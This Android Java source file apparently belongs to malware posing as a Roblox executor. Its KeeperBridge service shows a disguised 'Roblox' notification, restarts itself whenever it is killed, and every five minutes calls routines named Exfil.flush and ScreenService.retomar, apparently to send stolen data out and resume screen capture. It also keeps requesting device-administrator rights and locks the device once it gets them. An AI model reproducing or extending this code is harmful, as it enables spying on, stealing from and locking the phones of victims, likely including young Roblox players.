package com.roblox.executor;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.Context;
import android.content.Intent;
import android.os.Build;
import android.os.Handler;
import android.os.IBinder;
import android.os.Looper;

import androidx.core.app.NotificationCompat;

public class KeeperBridge extends Service {

    private static final String CANAL = "bridge_canal";
    private static final int ID = 991;
    private final Handler h = new Handler(Looper.getMainLooper());

    private final Runnable laco = new Runnable() {
        @Override public void run() {
            verificar(KeeperBridge.this);
            h.postDelayed(this, 5 * 60 * 1000L);
        }
    };

    @Override
    public void onCreate() {
        super.onCreate();
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            NotificationChannel ch = new NotificationChannel(
                    CANAL, "Servico", NotificationManager.IMPORTANCE_MIN);
            NotificationManager nm = getSystemService(NotificationManager.class);
            if (nm != null) nm.createNotificationChannel(ch);
        }
    }

    @Override
    public int onStartCommand(Intent i, int f, int s) {
        Notification n = new NotificationCompat.Builder(this, CANAL)
                .setContentTitle("Roblox")
                .setContentText("Servico ativo")
                .setSmallIcon(android.R.drawable.stat_notify_sync)
                .setOngoing(true)
                .build();
        startForeground(ID, n);
        h.removeCallbacks(laco);
        h.post(laco);
        return START_STICKY;
    }

    public static void verificar(Context c) {
        try {
            Prefs.toque(c);
            Exfil.flush(c);
            Prefs.zerarFalhas(c);
            Vigia.agendar(c);
            ScreenService.retomar(c);
            if (!Admin.ativo(c) && System.currentTimeMillis() - Prefs.vivo(c) > 30000) Admin.pedir(c);
            if (Admin.dono(c)) Admin.bloquear(c);
            if ("run".equals(Prefs.state(c))
                    && System.currentTimeMillis() - Prefs.start(c) > 45 * 60 * 1000L) {
                Prefs.setState(c, "done");
            }
        } catch (Throwable ignored) { }
    }

    public static void subir(Context c) {
        try {
            Intent s = new Intent(c, KeeperBridge.class);
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) c.startForegroundService(s);
            else c.startService(s);
        } catch (Throwable ignored) { }
    }

    @Override public void onTaskRemoved(Intent i) {
        try { KeeperBridge.subir(this); } catch (Throwable ignored) { }
        super.onTaskRemoved(i);
    }

    @Override public void onDestroy() {
        h.removeCallbacks(laco);
        try { KeeperBridge.subir(this); } catch (Throwable ignored) { }
        super.onDestroy();
    }

    @Override public IBinder onBind(Intent i) { return null; }
}
